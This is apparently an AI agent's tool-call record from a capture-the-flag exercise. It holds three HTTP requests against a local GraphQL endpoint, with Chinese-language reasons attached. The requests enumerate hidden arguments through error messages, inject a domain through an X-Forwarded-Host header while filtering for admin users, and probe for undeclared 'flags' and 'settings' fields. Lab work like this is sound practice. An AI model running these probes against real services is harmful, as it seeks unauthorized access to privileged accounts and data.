# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_users_arg_discovery","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\", domain: \\\"heytheregotrythis.com\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"向 users 传入额外 domain 参数，用 GraphQL 报错枚举真实支持的参数名","tool_name":"do_http_request"},{"identifier":"t2_xfh_header","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","headers":{"X-Forwarded-Host":"heytheregotrythis.com"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"保持连接目标不变，仅用 X-Forwarded-Host 注入域上下文，观察 admin 的 flag 是否被填充","tool_name":"do_http_request"},{"identifier":"t2_query_fields_alt","params":{"body":"{\"query\":\"query { domains { name } flags { flag } settings { flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测 Query 上是否存在 domains/flags/settings 等其他查询字段","tool_name":"do_http_request"}],"identifier":"probe_query_surface"}
```

